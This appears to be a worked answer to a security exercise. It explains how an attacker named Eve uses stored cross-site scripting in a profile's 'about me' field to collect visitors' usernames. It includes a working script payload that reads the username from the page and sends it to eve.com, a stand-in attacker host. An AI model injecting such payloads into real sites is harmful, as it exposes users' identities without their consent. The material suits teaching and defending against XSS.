

To discover the usernames of users visiting her profile, Eve can exploit a **Stored Cross-Site Scripting (XSS)** vulnerability. Since `friendly.com` renders the content of the "about me" section directly into the HTML of the profile page, Eve can inject a malicious `<script>` payload that executes in the context of the visitors' browsers.

The attack proceeds as follows:

1. **Script Injection**: Eve adds a JavaScript payload to her "about me" section. For example:
   ```html
   <script>
     // 1. Locate the DOM element displaying the logged-in user's username
     // (The exact selector depends on friendly.com's implementation, e.g., a header div/span)
     const usernameEl = document.querySelector('#current-user, .username, header [data-role="user-name"]');
     
     if (usernameEl) {
       const visitorUsername = usernameEl.innerText;

       // 2. Exfiltrate the extracted username to a server under Eve's control
       const img = new Image();
       img.src = 'http://eve.com/log?visitor=' + encodeURIComponent(visitorUsername);
     }
   </script>
   ```

2. **Execution Context**: When a user logs in and navigates to Eve's profile, the browser requests the page from `friendly.com`. The server responds with the HTML containing the visitor's username and the "about me" section. Because the malicious script is served from `friendly.com`, it executes with the same origin privileges as the site's legitimate code, granting it full access to the DOM.

3. **Data Extraction & Exfiltration**: 
   - **Extraction**: The script queries the DOM to find the specific HTML element where the platform injects the visitor's username. It retrieves the `.innerText` (or `.textContent`) of that element.
   - **Exfiltration**: Using a lightweight HTTP request method (such as creating an `Image` object, using `fetch()`, or `XMLHttpRequest`), the script initiates a GET request to `http://eve.com/log` and attaches the victim's username as a query parameter. The victim's browser automatically sends this request in the background.

4. **Logging**: Eve's server (`eve.com`) receives the request, parses the URL parameters, and logs the `visitor` value. By collecting these requests over time, Eve builds a complete list of the usernames of everyone who viewed her profile.

**Rigorous Reasoning**: 
This attack succeeds because the application violates the principle of input validation/output encoding by allowing raw HTML/JavaScript to be stored and later rendered without sanitization. The XSS vulnerability allows arbitrary client-side code to run in the context of the victim's authenticated session. Since the username is visibly rendered on the page for the logged-in user, it exists as a text node in the DOM, which the injected script can read. Furthermore, the same-origin policy does not block outbound requests to external domains (unless a strict Content Security Policy is enforced, which is not indicated), enabling seamless data exfiltration to Eve's server without the user's awareness or interaction.